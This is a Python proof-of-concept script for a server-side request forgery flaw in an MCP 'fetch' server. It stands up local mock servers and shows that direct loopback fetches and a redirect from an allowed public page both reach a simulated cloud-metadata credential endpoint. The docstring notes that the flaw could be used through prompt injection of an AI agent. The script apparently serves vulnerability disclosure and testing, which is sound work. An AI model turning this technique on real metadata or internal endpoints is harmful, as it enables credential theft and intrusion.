#!/usr/bin/env python3
"""PoC: SSRF (CWE-918) in modelcontextprotocol/servers `fetch` server.

Drives the target's OWN functions (mcp_server_fetch.server.fetch_url and
check_may_autonomously_fetch_url) -- no reimplementation -- to prove the server
will fetch loopback / internal-only URLs and return their contents, and that
the robots.txt gate does not stop it. Exploited by an agent under indirect
prompt injection to reach cloud metadata / internal admin endpoints.
"""
import asyncio, json, threading, http.server, socketserver, sys

from mcp_server_fetch.server import fetch_url, check_may_autonomously_fetch_url

UA = "ModelContextProtocol/1.0 (Autonomous; +https://github.com/modelcontextprotocol/servers)"
SECRET = "AKIA-INTERNAL-METADATA-CREDENTIAL-9f2c31 (simulated 169.254.169.254 IAM cred)"

class InternalHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        if self.path == "/robots.txt":
            # Internal services typically have no robots.txt -> 404.
            self.send_response(404); self.end_headers(); self.wfile.write(b"not found")
            return
        # Simulated internal-only endpoint (e.g. cloud metadata service).
        body = SECRET.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers(); self.wfile.write(body)

class RedirectHandler(http.server.BaseHTTPRequestHandler):
    target = None
    def log_message(self, *a): pass
    def do_GET(self):
        if self.path == "/robots.txt":
            # "Public" site allows everything.
            self.send_response(200); self.send_header("Content-Type","text/plain")
            self.end_headers(); self.wfile.write(b"User-agent: *\nAllow: /\n"); return
        # Open redirect / attacker-controlled public page -> internal.
        self.send_response(302); self.send_header("Location", self.target)
        self.end_headers()

def serve(handler):
    httpd = socketserver.TCPServer(("127.0.0.1", 0), handler)
    port = httpd.server_address[1]
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd, port

async def main():
    result = {"finding": "EPI-EXT-FETCH-SSRF-001", "target": "modelcontextprotocol/servers :: src/fetch"}

    internal_httpd, iport = serve(InternalHandler)
    internal_url = f"http://127.0.0.1:{iport}/latest/meta-data/iam/security-credentials/"

    # --- Scenario A: direct loopback fetch, robots gate bypassed via 404 ---
    a = {"scenario": "direct-loopback", "url": internal_url}
    try:
        await check_may_autonomously_fetch_url(internal_url, UA)
        a["autonomous_fetch_gate"] = "ALLOWED (robots.txt 404 -> treated as allow)"
        content, prefix = await fetch_url(internal_url, UA, force_raw=True)
        a["fetched_content"] = content.strip()
        a["ssrf_reached_internal"] = SECRET in content
    except Exception as e:
        a["error"] = repr(e)
        a["ssrf_reached_internal"] = False
    result["scenario_a"] = a

    # --- Scenario B: redirect-based SSRF from an allowed "public" URL ---
    RedirectHandler.target = internal_url
    redir_httpd, rport = serve(RedirectHandler)
    public_url = f"http://127.0.0.1:{rport}/article"
    b = {"scenario": "redirect-to-internal", "public_url": public_url, "redirects_to": internal_url}
    try:
        await check_may_autonomously_fetch_url(public_url, UA)  # public robots allows
        b["autonomous_fetch_gate"] = "ALLOWED (public robots.txt)"
        content, prefix = await fetch_url(public_url, UA, force_raw=True)
        b["fetched_content"] = content.strip()
        b["ssrf_reached_internal"] = SECRET in content  # follow_redirects=True pulls internal
    except Exception as e:
        b["error"] = repr(e)
        b["ssrf_reached_internal"] = False
    result["scenario_b"] = b

    result["verdict"] = "VULNERABLE" if (a.get("ssrf_reached_internal") or b.get("ssrf_reached_internal")) else "not-reproduced"
    print(json.dumps(result, indent=2))

asyncio.run(main())
